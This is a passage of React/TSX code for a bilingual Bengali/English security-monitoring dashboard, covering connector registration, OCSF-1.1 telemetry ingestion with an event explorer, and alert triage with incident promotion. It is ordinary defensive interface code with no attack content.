      {/* ===================================================================== */}
      {/* TAB 1: CONNECTORS & HEALTH                                            */}
      {/* ===================================================================== */}
      {subTab === 'connectors' && (
        <div className="space-y-4">
          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3">
            <div>
              <h3 className="text-sm font-bold text-slate-100">
                {bn ? 'নিবন্ধিত ১৩-ধরনের টেলিমেট্রি কানেক্টর' : 'Registered Ingestion Connectors (13 Approved Types)'}
              </h3>
              <p className="text-xs text-slate-400">
                {bn
                  ? 'প্রতিটি ইভেন্ট কেবল নিবন্ধিত ও সক্রিয় কানেক্টরের মাধ্যমে গৃহীত হয়। OT/SCADA ট্যাপ সর্বদা প্যাসিভ মোডে বাধ্যতামূলক।'
                  : 'Events are cryptographically bound to registered ACTIVE connectors. OT/SCADA taps enforce passive-only operation in both API and database rules.'}
              </p>
            </div>
            <button
              type="button"
              onClick={() => setShowConnForm((p) => !p)}
              className="inline-flex items-center gap-1.5 rounded-md bg-cyan-500 px-3.5 py-2 text-xs font-semibold text-slate-950 hover:bg-cyan-400 cursor-pointer shrink-0"
            >
              <Plus className="h-3.5 w-3.5" />
              {bn ? 'নতুন কানেক্টর নিবন্ধন' : 'Register Connector'}
            </button>
          </div>

          {showConnForm && (
            <form
              onSubmit={(e) => void handleRegisterConnector(e)}
              className="rounded-lg border border-cyan-500/30 bg-[#0D1426] p-4 grid grid-cols-1 md:grid-cols-3 gap-3"
            >
              <div className="md:col-span-2">
                <label className="block text-[11px] font-mono text-slate-400 mb-1">
                  {bn ? 'কানেক্টরের নাম' : 'Connector Name'}
                </label>
                <input
                  type="text"
                  required
                  minLength={3}
                  maxLength={120}
                  value={connName}
                  onChange={(e) => setConnName(e.target.value)}
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100"
                />
              </div>

              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">
                  {bn ? 'কানেক্টরের ধরন (১৩টি অনুমোদিত)' : 'Connector Type (13 Approved)'}
                </label>
                <select
                  value={connType}
                  onChange={(e) => handleConnectorTypeChange(e.target.value as ConnectorType)}
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100"
                >
                  {CONNECTOR_TYPE_VALUES.map((ct) => (
                    <option key={ct} value={ct}>
                      {bn ? CONNECTOR_TYPE_LABELS[ct].bn : CONNECTOR_TYPE_LABELS[ct].en}
                    </option>
                  ))}
                </select>
              </div>

              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">
                  {bn ? 'অথেনটিকেশন মোড' : 'Authentication Mode'}
                </label>
                <select
                  value={connAuthMode}
                  onChange={(e) => setConnAuthMode(e.target.value as ConnectorAuthMode)}
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100 font-mono"
                >
                  {CONNECTOR_AUTH_MODE_VALUES.map((m) => (
                    <option key={m} value={m}>
                      {m}
                    </option>
                  ))}
                </select>
              </div>

              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">
                  {bn ? 'রিট্রাই নীতি' : 'Retry Policy'}
                </label>
                <select
                  value={connRetry}
                  onChange={(e) => setConnRetry(e.target.value as ConnectorRetryPolicy)}
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100 font-mono"
                >
                  {CONNECTOR_RETRY_POLICY_VALUES.map((r) => (
                    <option key={r} value={r}>
                      {r}
                    </option>
                  ))}
                </select>
              </div>

              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">
                  {bn ? 'রেট লিমিট (ইভেন্ট/মিনিট)' : 'Rate Limit (events/min)'}
                </label>
                <input
                  type="number"
                  min={1}
                  max={100000}
                  value={connRateLimit}
                  onChange={(e) => setConnRateLimit(Number(e.target.value))}
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100 font-mono"
                />
              </div>

              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">
                  {bn ? 'প্রভেন্যান্স' : 'Provenance'}
                </label>
                <select
                  value={connProvenance}
                  onChange={(e) => setConnProvenance(e.target.value as SiemProvenance)}
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100 font-mono"
                >
                  {SIEM_PROVENANCE_VALUES.map((p) => (
                    <option key={p} value={p}>
                      {p}
                    </option>
                  ))}
                </select>
              </div>

              <div className="md:col-span-2 flex items-center gap-3 pt-4">
                <label className="inline-flex items-center gap-2 text-xs text-slate-200 cursor-pointer">
                  <input
                    type="checkbox"
                    checked={connType === 'ot_passive_tap' ? true : connOtPassive}
                    disabled={connType === 'ot_passive_tap'}
                    onChange={(e) => setConnOtPassive(e.target.checked)}
                    className="rounded border-slate-600"
                  />
                  <span>
                    {bn
                      ? 'OT/SCADA প্যাসিভ-অনলি গার্ডরেইল বাধ্যতামূলক (কোনো সক্রিয় কন্ট্রোল কমান্ড নয়)'
                      : 'Enforce OT/SCADA passive-only guardrail (zero active control actions)'}
                  </span>
                </label>
                {connType === 'ot_passive_tap' && (
                  <span className="rounded bg-amber-500/20 border border-amber-500/40 px-2 py-0.5 text-[10px] font-mono text-amber-300">
                    LOCKED ON
                  </span>
                )}
              </div>

              <div className="md:col-span-3 flex items-center justify-end gap-2 pt-2 border-t border-slate-800">
                <button
                  type="button"
                  onClick={() => setShowConnForm(false)}
                  className="rounded border border-slate-700 px-3 py-1.5 text-xs text-slate-300 hover:bg-slate-800 cursor-pointer"
                >
                  {bn ? 'বাতিল' : 'Cancel'}
                </button>
                <button
                  type="submit"
                  disabled={busy}
                  className="rounded bg-emerald-500 px-4 py-1.5 text-xs font-semibold text-slate-950 hover:bg-emerald-400 cursor-pointer disabled:opacity-50"
                >
                  {bn ? 'কানেক্টর সংরক্ষণ করুন' : 'Save Connector'}
                </button>
              </div>
            </form>
          )}

          {connectors.length === 0 ? (
            <div className="rounded-lg border border-dashed border-slate-700 bg-[#0D1426]/60 p-8 text-center space-y-2">
              <Inbox className="h-8 w-8 text-slate-500 mx-auto" />
              <div className="text-sm font-semibold text-slate-200">
                {bn ? 'কোনো টেলিমেট্রি কানেক্টর নিবন্ধিত নেই' : 'No Telemetry Connectors Registered Yet'}
              </div>
              <p className="text-xs text-slate-400 max-w-md mx-auto">
                {bn
                  ? 'OCSF-1.1 ইভেন্ট ইনজেশন ও কোরিলেশন শুরু করতে উপরের "নতুন কানেক্টর নিবন্ধন" বাটনে ক্লিক করুন।'
                  : 'Register your first ingestion connector above to activate OCSF-1.1 event ingestion, quarantine DLQ, and baseline alert correlation.'}
              </p>
            </div>
          ) : (
            <div className="grid grid-cols-1 lg:grid-cols-2 gap-3">
              {connectors.map((conn) => {
                const gap = isIngestionGap(conn);
                return (
                  <div
                    key={conn.id}
                    className="rounded-lg border border-slate-800 bg-[#0D1426] p-4 space-y-3"
                  >
                    <div className="flex items-start justify-between gap-2">
                      <div>
                        <div className="flex items-center gap-2 flex-wrap">
                          <span className="text-sm font-bold text-slate-100">{conn.name}</span>
                          <span
                            className={`rounded border px-1.5 py-0.5 text-[10px] font-mono font-semibold ${
                              conn.status === 'ACTIVE'
                                ? 'bg-emerald-500/15 text-emerald-300 border-emerald-500/40'
                                : conn.status === 'PAUSED'
                                  ? 'bg-amber-500/15 text-amber-300 border-amber-500/40'
                                  : 'bg-rose-500/15 text-rose-300 border-rose-500/40'
                            }`}
                          >
                            {conn.status}
                          </span>
                          {conn.otPassiveEnforced && (
                            <span className="rounded bg-cyan-500/15 border border-cyan-500/40 px-1.5 py-0.5 text-[10px] font-mono text-cyan-300">
                              OT PASSIVE
                            </span>
                          )}
                        </div>
                        <div className="mt-1 text-[11px] text-slate-400 font-mono">
                          {bn ? CONNECTOR_TYPE_LABELS[conn.connectorType].bn : CONNECTOR_TYPE_LABELS[conn.connectorType].en} · {conn.authMode} · {conn.retryPolicy}
                        </div>
                      </div>
                      <span className="text-[10px] font-mono text-slate-500">{conn.provenance}</span>
                    </div>

                    <div className="grid grid-cols-3 gap-2 text-xs font-mono">
                      <div className="rounded bg-[#0A1020] border border-slate-800 px-2.5 py-1.5">
                        <div className="text-[10px] text-slate-500">ACCEPTED</div>
                        <div className="text-emerald-300 font-bold">{conn.ingestedEventCount}</div>
                      </div>
                      <div className="rounded bg-[#0A1020] border border-slate-800 px-2.5 py-1.5">
                        <div className="text-[10px] text-slate-500">QUARANTINED</div>
                        <div className="text-amber-300 font-bold">{conn.quarantinedEventCount}</div>
                      </div>
                      <div className="rounded bg-[#0A1020] border border-slate-800 px-2.5 py-1.5">
                        <div className="text-[10px] text-slate-500">RATE CAP</div>
                        <div className="text-slate-200 font-bold">{conn.rateLimitPerMin}/m</div>
                      </div>
                    </div>

                    <div className="flex items-center justify-between gap-2 text-[11px] pt-2 border-t border-slate-800/80">
                      <div className="flex items-center gap-1.5 font-mono">
                        <Clock className="h-3.5 w-3.5 text-slate-500" />
                        {conn.lastIngestedAtMs > 0 ? (
                          <span className={gap ? 'text-amber-300' : 'text-slate-400'}>
                            {new Date(conn.lastIngestedAtMs).toLocaleString()}
                          </span>
                        ) : (
                          <span className="text-amber-300">
                            {bn ? 'ইনজেশন গ্যাপ: এখনো কোনো ইভেন্ট আসেনি' : 'INGESTION GAP: Awaiting first telemetry'}
                          </span>
                        )}
                      </div>

                      {conn.status !== 'REVOKED' && (
                        <div className="flex items-center gap-1.5">
                          {conn.status === 'ACTIVE' ? (
                            <button
                              type="button"
                              disabled={busy}
                              onClick={() => void handleConnectorStatusChange(conn, 'PAUSED')}
                              className="inline-flex items-center gap-1 rounded border border-amber-500/40 bg-amber-500/10 px-2 py-1 text-[10px] font-mono text-amber-300 hover:bg-amber-500/20 cursor-pointer"
                            >
                              <PauseCircle className="h-3 w-3" />
                              Pause
                            </button>
                          ) : (
                            <button
                              type="button"
                              disabled={busy}
                              onClick={() => void handleConnectorStatusChange(conn, 'ACTIVE')}
                              className="inline-flex items-center gap-1 rounded border border-emerald-500/40 bg-emerald-500/10 px-2 py-1 text-[10px] font-mono text-emerald-300 hover:bg-emerald-500/20 cursor-pointer"
                            >
                              <PlayCircle className="h-3 w-3" />
                              Resume
                            </button>
                          )}
                          <button
                            type="button"
                            disabled={busy}
                            onClick={() => void handleConnectorStatusChange(conn, 'REVOKED')}
                            className="inline-flex items-center gap-1 rounded border border-rose-500/40 bg-rose-500/10 px-2 py-1 text-[10px] font-mono text-rose-300 hover:bg-rose-500/20 cursor-pointer"
                          >
                            <Lock className="h-3 w-3" />
                            Revoke
                          </button>
                        </div>
                      )}
                    </div>
                  </div>
                );
              })}
            </div>
          )}

          {/* Baseline 6 Correlation Rules Reference */}
          <div className="rounded-lg border border-slate-800 bg-[#0D1426] p-4 space-y-3">
            <div className="flex items-center justify-between">
              <h4 className="text-xs font-mono font-bold uppercase tracking-wider text-cyan-300">
                {bn ? 'সক্রিয় ৬টি বেসলাইন কোরিলেশন রুল (OCSF-1.1)' : 'Active Deterministic Correlation Rules (6 Baseline Rules)'}
              </h4>
              <span className="text-[10px] font-mono text-slate-500">Phase 3 Core Engine</span>
            </div>
            <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-2.5">
              {BASELINE_CORRELATION_RULES.map((rule) => (
                <div key={rule.ruleId} className="rounded border border-slate-800 bg-[#0A1020] p-3 space-y-1">
                  <div className="flex items-center justify-between gap-2">
                    <span className="text-[11px] font-mono font-bold text-cyan-300">{rule.ruleId}</span>
                    <span className={`rounded border px-1.5 py-0.5 text-[9px] font-mono ${SEVERITY_BADGE[rule.severity]}`}>
                      {rule.severity}
                    </span>
                  </div>
                  <div className="text-xs font-semibold text-slate-200">
                    {bn ? rule.titleBn : rule.titleEn}
                  </div>
                  <div className="text-[10px] font-mono text-slate-400">
                    {rule.mitreTechnique} · {rule.category} · threshold={rule.thresholdCount}
                  </div>
                </div>
              ))}
            </div>
          </div>
        </div>
      )}

      {/* ===================================================================== */}
      {/* TAB 2: OCSF-1.1 INGESTION PIPELINE & EVENT EXPLORER                   */}
      {/* ===================================================================== */}
      {subTab === 'events' && (
        <div className="space-y-5">
          {/* Ingestion Submission Card */}
          <form
            onSubmit={(e) => void handleIngestBatch(e)}
            className="rounded-lg border border-cyan-500/30 bg-[#0D1426] p-4 space-y-4"
          >
            <div className="flex flex-col md:flex-row md:items-center justify-between gap-3">
              <div>
                <h3 className="text-sm font-bold text-slate-100">
                  {bn ? 'OCSF-1.1 টেলিমেট্রি ব্যাচ ইনজেশন পাইপলাইন' : 'OCSF-1.1 Telemetry Batch Ingestion Pipeline'}
                </h3>
                <p className="text-xs text-slate-400">
                  POST /api/v1/siem/ingest → Quarantine DLQ → OCSF-1.1 → SHA-256 Dedup → Correlation Alerts
                </p>
              </div>
              <div className="flex flex-wrap gap-2">
                <button
                  type="button"
                  onClick={() => {
                    setIngestProvenance('SIMULATED');
                    setRawJsonPayload(buildSampleCorrelationBurst());
                  }}
                  className="rounded border border-amber-500/40 bg-amber-500/10 px-2.5 py-1.5 text-[11px] font-mono text-amber-300 hover:bg-amber-500/20 cursor-pointer"
                >
                  {bn ? '৫-ইভেন্ট কোরিলেশন টেস্ট লোড' : 'Load 5-Event Correlation Test Burst (SIMULATED)'}
                </button>
                <button
                  type="button"
                  onClick={() => {
                    setIngestProvenance('SIMULATED');
                    setRawJsonPayload(buildSampleOtPassiveBurst());
                  }}
                  className="rounded border border-cyan-500/40 bg-cyan-500/10 px-2.5 py-1.5 text-[11px] font-mono text-cyan-300 hover:bg-cyan-500/20 cursor-pointer"
                >
                  {bn ? 'OT প্যাসিভ ট্যাপ টেস্ট' : 'Load OT Passive Burst (SIMULATED)'}
                </button>
              </div>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
              <div className="md:col-span-2">
                <label className="block text-[11px] font-mono text-slate-400 mb-1">
                  {bn ? 'সক্রিয় কানেক্টর নির্বাচন করুন' : 'Select Active Connector'}
                </label>
                <select
                  value={selectedConnectorId}
                  onChange={(e) => setSelectedConnectorId(e.target.value)}
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100 font-mono"
                >
                  <option value="">
                    {connectors.filter((c) => c.status === 'ACTIVE').length === 0
                      ? bn
                        ? '-- প্রথমে ট্যাব ১ থেকে একটি ACTIVE কানেক্টর নিবন্ধন করুন --'
                        : '-- Register an ACTIVE connector in Tab 1 first --'
                      : bn
                        ? '-- কানেক্টর নির্বাচন করুন --'
                        : '-- Choose active connector --'}
                  </option>
                  {connectors
                    .filter((c) => c.status === 'ACTIVE')
                    .map((c) => (
                      <option key={c.id} value={c.id}>
                        {c.name} [{c.connectorType}{c.otPassiveEnforced ? ' · OT PASSIVE' : ''}]
                      </option>
                    ))}
                </select>
              </div>
              <div>
                <label className="block text-[11px] font-mono text-slate-400 mb-1">
                  {bn ? 'টেলিমেট্রি প্রভেন্যান্স ট্যাগ' : 'Telemetry Provenance Tag'}
                </label>
                <select
                  value={ingestProvenance}
                  onChange={(e) => setIngestProvenance(e.target.value as SiemProvenance)}
                  className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100 font-mono"
                >
                  {SIEM_PROVENANCE_VALUES.map((p) => (
                    <option key={p} value={p}>
                      {p}
                    </option>
                  ))}
                </select>
              </div>
            </div>

            <div>
              <label className="block text-[11px] font-mono text-slate-400 mb-1">
                {bn ? 'JSON টেলিমেট্রি ব্যাচ (১–৫০টি ইভেন্ট)' : 'JSON Telemetry Batch (1–50 events)'}
              </label>
              <textarea
                rows={8}
                value={rawJsonPayload}
                onChange={(e) => setRawJsonPayload(e.target.value)}
                className="w-full rounded border border-slate-700 bg-[#080D1A] p-3 text-xs font-mono text-slate-200 focus:border-cyan-500 focus:outline-none"
              />
            </div>

            <div className="flex items-center justify-between gap-3">
              <span className="text-[11px] text-slate-400">
                {bn
                  ? 'ত্রুটিপূর্ণ ইভেন্ট কখনো নীরবে মুছে ফেলা হয় না — কোয়ারেন্টাইন DLQ-তে সংরক্ষিত থাকে।'
                  : 'Malformed records are never silently dropped — they are routed to Quarantine DLQ with SHA-256 digest.'}
              </span>
              <button
                type="submit"
                disabled={busy || !selectedConnectorId}
                className="inline-flex items-center gap-2 rounded-md bg-cyan-500 px-4 py-2 text-xs font-semibold text-slate-950 hover:bg-cyan-400 cursor-pointer disabled:opacity-50"
              >
                <Send className="h-3.5 w-3.5" />
                {bn ? 'পাইপলাইনে ইনজেস্ট করুন' : 'Run Ingestion Pipeline'}
              </button>
            </div>
          </form>

          {/* Last Pipeline Run Breakdown */}
          {lastIngestResult && (
            <div className="rounded-lg border border-emerald-500/35 bg-[#0D1426] p-4 space-y-3">
              <div className="flex flex-wrap items-center justify-between gap-2">
                <div className="text-xs font-mono font-bold text-emerald-300">
                  LAST PIPELINE EXECUTION · {lastIngestResult.pipeline.correlationId}
                </div>
                <div className="text-[11px] font-mono text-slate-400">
                  Accepted: {lastIngestResult.persistedAccepted} · Quarantined: {lastIngestResult.persistedQuarantined} · Replay Skipped: {lastIngestResult.skippedExistingDuplicates} · New Alerts: {lastIngestResult.persistedAlerts}
                </div>
              </div>
              <div className="grid grid-cols-1 md:grid-cols-5 gap-2">
                {lastIngestResult.pipeline.pipelineStages.map((st) => (
                  <div
                    key={st.stage}
                    className={`rounded border p-2.5 text-[11px] space-y-1 ${
                      st.status === 'WARNING'
                        ? 'border-amber-500/40 bg-amber-950/20'
                        : 'border-slate-800 bg-[#0A1020]'
                    }`}
                  >
                    <div className="font-mono font-bold text-slate-200 text-[10px]">{st.stage}</div>
                    <div className="text-slate-400 leading-snug">{st.detail}</div>
                  </div>
                ))}
              </div>
            </div>
          )}

          {/* Event Explorer */}
          <div className="rounded-lg border border-slate-800 bg-[#0D1426] p-4 space-y-4">
            <div className="flex flex-col md:flex-row md:items-center justify-between gap-3">
              <h3 className="text-sm font-bold text-slate-100">
                {bn ? 'অপরিবর্তনীয় OCSF-1.1 ইভেন্ট এক্সপ্লোরার (Append-Only)' : 'Immutable OCSF-1.1 Event Explorer (Append-Only)'}
              </h3>
              <div className="flex flex-wrap items-center gap-2">
                <div className="relative">
                  <Search className="h-3.5 w-3.5 text-slate-500 absolute left-2.5 top-2.5" />
                  <input
                    type="text"
                    value={eventSearch}
                    onChange={(e) => setEventSearch(e.target.value)}
                    placeholder={bn ? 'হোস্ট, অ্যাকশন, MITRE খুঁজুন...' : 'Search host, action, MITRE...'}
                    className="rounded border border-slate-700 bg-[#0A1020] pl-8 pr-3 py-1.5 text-xs text-slate-200"
                  />
                </div>
                <select
                  value={eventCategoryFilter}
                  onChange={(e) => setEventCategoryFilter(e.target.value)}
                  className="rounded border border-slate-700 bg-[#0A1020] px-2.5 py-1.5 text-xs text-slate-200 font-mono"
                >
                  <option value="ALL">ALL CATEGORIES</option>
                  {OCSF_CATEGORY_VALUES.map((c) => (
                    <option key={c} value={c}>
                      {c}
                    </option>
                  ))}
                </select>
                <select
                  value={eventQuarantineFilter}
                  onChange={(e) => setEventQuarantineFilter(e.target.value as 'ALL' | 'ACCEPTED' | 'QUARANTINED')}
                  className="rounded border border-slate-700 bg-[#0A1020] px-2.5 py-1.5 text-xs text-slate-200 font-mono"
                >
                  <option value="ALL">ACCEPTED + QUARANTINED</option>
                  <option value="ACCEPTED">ACCEPTED ONLY</option>
                  <option value="QUARANTINED">QUARANTINED DLQ ONLY</option>
                </select>
              </div>
            </div>

            {filteredEvents.length === 0 ? (
              <div className="py-8 text-center text-xs text-slate-500">
                {bn ? 'ফিল্টারের সাথে মিলে এমন কোনো ইভেন্ট পাওয়া যায়নি।' : 'No persisted OCSF-1.1 events match the current filter.'}
              </div>
            ) : (
              <div className="overflow-x-auto">
                <table className="w-full text-left text-xs">
                  <thead className="border-b border-slate-800 text-[10px] font-mono uppercase text-slate-400">
                    <tr>
                      <th className="py-2 pr-3">Status / Sev</th>
                      <th className="py-2 pr-3">Category / Action</th>
                      <th className="py-2 pr-3">Target / Actor</th>
                      <th className="py-2 pr-3">Summary & MITRE</th>
                      <th className="py-2">Idempotency / Provenance</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-slate-800/70">
                    {filteredEvents.map((ev) => (
                      <tr key={ev.id} className="hover:bg-slate-900/40 align-top">
                        <td className="py-2.5 pr-3 whitespace-nowrap space-y-1">
                          <div>
                            <span className={`rounded border px-1.5 py-0.5 text-[10px] font-mono ${SEVERITY_BADGE[ev.severity]}`}>
                              {ev.severity}
                            </span>
                          </div>
                          {ev.quarantineStatus === 'QUARANTINED' && (
                            <div>
                              <span className="rounded bg-amber-500/20 border border-amber-500/40 px-1.5 py-0.5 text-[9px] font-mono text-amber-300">
                                QUARANTINED DLQ
                              </span>
                            </div>
                          )}
                        </td>
                        <td className="py-2.5 pr-3 font-mono">
                          <div className="text-cyan-300 text-[11px]">{ev.category}</div>
                          <div className="text-slate-300">{ev.action}</div>
                          <div className="text-[10px] text-slate-500">{ev.outcome}</div>
                        </td>
                        <td className="py-2.5 pr-3 font-mono">
                          <div className="text-slate-200">{ev.targetAsset}</div>
                          <div className="text-[10px] text-slate-400">
                            {ev.actorLabel} @ {ev.sourceHost}
                            {ev.sourceIp ? ` (${ev.sourceIp})` : ''}
                          </div>
                        </td>
                        <td className="py-2.5 pr-3 max-w-md">
                          <div className="text-slate-200">{ev.summary}</div>
                          {ev.quarantineReason && (
                            <div className="mt-1 text-[11px] text-amber-300 font-mono">
                              DLQ Reason: {ev.quarantineReason}
                            </div>
                          )}
                          {ev.mitreTechniques.length > 0 && (
                            <div className="mt-1 flex flex-wrap gap-1">
                              {ev.mitreTechniques.map((m) => (
                                <span
                                  key={m}
                                  className="rounded bg-rose-500/15 border border-rose-500/30 px-1.5 py-0.5 text-[10px] font-mono text-rose-300"
                                >
                                  {m}
                                </span>
                              ))}
                            </div>
                          )}
                        </td>
                        <td className="py-2.5 font-mono text-[10px] text-slate-400 whitespace-nowrap">
                          <div>key:{ev.idempotencyKey.slice(0, 12)}…</div>
                          <div>sha:{ev.rawDigestSha256.slice(0, 12)}…</div>
                          <div className="text-slate-500">{ev.provenance}</div>
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            )}
          </div>
        </div>
      )}

      {/* ===================================================================== */}
      {/* TAB 3: LIVE ALERTS WORKBENCH                                          */}
      {/* ===================================================================== */}
      {subTab === 'alerts' && (
        <div className="space-y-4">
          <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3">
            <div>
              <h3 className="text-sm font-bold text-slate-100">
                {bn ? 'লাইভ অ্যালার্ট ট্রায়াজ ও ইনসিডেন্ট প্রমোশন ওয়ার্কবেঞ্চ' : 'Live Alerts Triage & Incident Promotion Workbench'}
              </h3>
              <p className="text-xs text-slate-400">
                OPEN → TRIAGED → IN_PROGRESS → ESCALATED → RESOLVED / FALSE_POSITIVE / SUPPRESSED
              </p>
            </div>
            <div className="flex flex-wrap items-center gap-2">
              <button
                type="button"
                disabled={busy}
                onClick={() => void handleRunCrossBatchCorrelation()}
                className="inline-flex items-center gap-1.5 rounded border border-cyan-500/40 bg-cyan-500/15 px-3 py-1.5 text-xs font-semibold text-cyan-200 hover:bg-cyan-500/25 cursor-pointer disabled:opacity-50"
              >
                <Activity className="h-3.5 w-3.5" />
                {bn ? 'কোরিলেশন চালান (২৪ঘ)' : 'Run Correlation (24h)'}
              </button>
              <Filter className="h-3.5 w-3.5 text-slate-500" />
              <select
                value={alertStatusFilter}
                onChange={(e) => setAlertStatusFilter(e.target.value)}
                className="rounded border border-slate-700 bg-[#0D1426] px-2.5 py-1.5 text-xs text-slate-200 font-mono"
              >
                <option value="ALL">ALL STATUSES</option>
                {ALERT_STATUS_VALUES.map((s) => (
                  <option key={s} value={s}>
                    {s}
                  </option>
                ))}
              </select>
              <select
                value={alertSeverityFilter}
                onChange={(e) => setAlertSeverityFilter(e.target.value)}
                className="rounded border border-slate-700 bg-[#0D1426] px-2.5 py-1.5 text-xs text-slate-200 font-mono"
              >
                <option value="ALL">ALL SEVERITIES</option>
                {SIEM_SEVERITY_VALUES.map((s) => (
                  <option key={s} value={s}>
                    {s}
                  </option>
                ))}
              </select>
            </div>
          </div>

          {selectedAlert && (
            <div className="rounded-lg border border-cyan-500/40 bg-[#0D1426] p-4 space-y-4">
              <div className="flex items-start justify-between gap-3">
                <div>
                  <div className="text-xs font-mono text-cyan-300">
                    {selectedAlert.ruleId} v{selectedAlert.ruleVersion} · {selectedAlert.mitreTechnique} · Confidence {selectedAlert.confidence}%
                  </div>
                  <div className="text-sm font-bold text-slate-100 mt-0.5">
                    {bn ? selectedAlert.titleBn : selectedAlert.titleEn}
                  </div>
                  <div className="text-[11px] font-mono text-slate-400 mt-1">
                    Target: {selectedAlert.targetAsset} · Triggering Events: {selectedAlert.eventIds.join(', ')}
                  </div>
                </div>
                <button
                  type="button"
                  onClick={() => setSelectedAlert(null)}
                  className="text-xs text-slate-400 hover:text-slate-200 cursor-pointer"
                >
                  ✕
                </button>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-2 gap-4 pt-3 border-t border-slate-800">
                {/* Transition Form */}
                <div className="space-y-2.5">
                  <div className="text-xs font-semibold text-slate-200">
                    {bn ? 'অ্যালার্টের অবস্থা পরিবর্তন করুন' : 'Transition Alert State'}
                  </div>
                  {ALLOWED_ALERT_TRANSITIONS[selectedAlert.status].length === 0 ? (
                    <div className="text-xs text-slate-400 font-mono">
                      Terminal state ({selectedAlert.status}) — no further non-admin transitions.
                    </div>
                  ) : (
                    <>
                      <select
                        value={alertNextStatus}
                        onChange={(e) => setAlertNextStatus(e.target.value as AlertStatus)}
                        className="w-full rounded border border-slate-700 bg-[#0A1020] px-3 py-2 text-xs text-slate-100 font-mono"
                      >
                        {ALLOWED_ALERT_TRANSITIONS[selectedAlert.status].map((st) => (
                          <option key={st} value={st}>
                            {selectedAlert.status} → {st}
                          </option>
                        ))}
                      </select>
                      <textarea
                        rows={2}
                        value={alertTriageNotes}
                        onChange={(e) => setAlertTriageNotes(e.target.value)}
                        placeholder={bn ? 'ট্রায়াজ নোট লিখুন...' : 'Document analyst triage notes...'}
                        className="w-full rounded border border-slate-700 bg-[#0A1020] p-2.5 text-xs text-slate-100"
                      />
                      <button
                        type="button"
                        disabled={busy}
                        onClick={() => void handleSubmitAlertTransition()}
                        className="rounded bg-cyan-500 px-3.5 py-1.5 text-xs font-semibold text-slate-950 hover:bg-cyan-400 cursor-pointer disabled:opacity-50"
                      >
                        {bn ? 'অবস্থা সংরক্ষণ ও অডিট করুন' : 'Save Triage Transition'}
                      </button>
                    </>
                  )}
                </div>

                {/* Promote to Incident */}
                <div className="space-y-2.5 md:border-l md:border-slate-800 md:pl-4">
                  <div className="text-xs font-semibold text-purple-300">
                    {bn ? 'ইনসিডেন্টে উন্নীত করুন (এক-ক্লিক)' : 'Promote Alert to Security Incident'}
                  </div>
                  {selectedAlert.incidentId ? (
                    <div className="rounded border border-purple-500/40 bg-purple-950/20 p-3 text-xs font-mono text-purple-200">
                      Already linked to Incident: {selectedAlert.incidentId}
                    </div>
                  ) : (
                    <>
                      <p className="text-[11px] text-slate-400">
                        {bn
                          ? 'একটি নতুন SecurityIncident তৈরি করবে, এই অ্যালার্টকে ESCALATED অবস্থায় লিংক করবে এবং WORM অডিট লগ করবে।'
                          : 'Creates a linked SecurityIncident with triggering event evidence, escalates this alert, and records WORM audit provenance.'}
                      </p>
                      <div className="flex items-center gap-2">
                        <select
                          value={promotePriority}
                          onChange={(e) => setPromotePriority(e.target.value as IncidentPriority)}
                          className="rounded border border-slate-700 bg-[#0A1020] px-3 py-1.5 text-xs text-slate-100 font-mono"
                        >
                          {INCIDENT_PRIORITY_VALUES.map((p) => (
                            <option key={p} value={p}>
                              Priority {p}
                            </option>
                          ))}
                        </select>
                        <button
                          type="button"
                          disabled={busy}
                          onClick={() => void handlePromoteAlert()}
                          className="inline-flex items-center gap-1.5 rounded bg-purple-500 px-3.5 py-1.5 text-xs font-semibold text-white hover:bg-purple-400 cursor-pointer disabled:opacity-50"
                        >
                          <ArrowUpRight className="h-3.5 w-3.5" />
                          {bn ? 'ইনসিডেন্ট তৈরি করুন' : 'Promote to Incident'}
                        </button>
                      </div>
                    </>
                  )}
                </div>
              </div>
            </div>
          )}

          {filteredAlerts.length === 0 ? (
            <div className="rounded-lg border border-dashed border-slate-700 bg-[#0D1426]/60 p-8 text-center text-xs text-slate-400">
              {bn
                ? 'কোনো সংরক্ষিত অ্যালার্ট নেই। ট্যাব ২-এ একটি টেলিমেট্রি ব্যাচ ইনজেস্ট করলে কোরিলেশন ইঞ্জিন স্বয়ংক্রিয়ভাবে অ্যালার্ট তৈরি করবে।'
                : 'No persisted alerts yet. Ingest a telemetry batch in Tab 2 to trigger deterministic baseline correlation alerts.'}
            </div>
          ) : (
            <div className="space-y-2.5">
              {filteredAlerts.map((al) => (
                <div
                  key={al.id}
                  className="rounded-lg border border-slate-800 bg-[#0D1426] p-4 flex flex-col md:flex-row md:items-center justify-between gap-3"
                >
                  <div className="space-y-1">
                    <div className="flex items-center gap-2 flex-wrap">
                      <span className={`rounded border px-1.5 py-0.5 text-[10px] font-mono font-bold ${SEVERITY_BADGE[al.severity]}`}>
                        {al.severity}
                      </span>
                      <span className={`rounded border px-1.5 py-0.5 text-[10px] font-mono ${ALERT_STATUS_BADGE[al.status]}`}>
                        {al.status}
                      </span>
                      <span className="text-[11px] font-mono text-cyan-300">{al.ruleId}</span>
                      <span className="text-[11px] font-mono text-rose-300">{al.mitreTechnique}</span>
                      <span className="text-[10px] font-mono text-slate-500">
                        conf:{al.confidence}% · {al.provenance}
                      </span>
                    </div>
                    <div className="text-sm font-semibold text-slate-100">
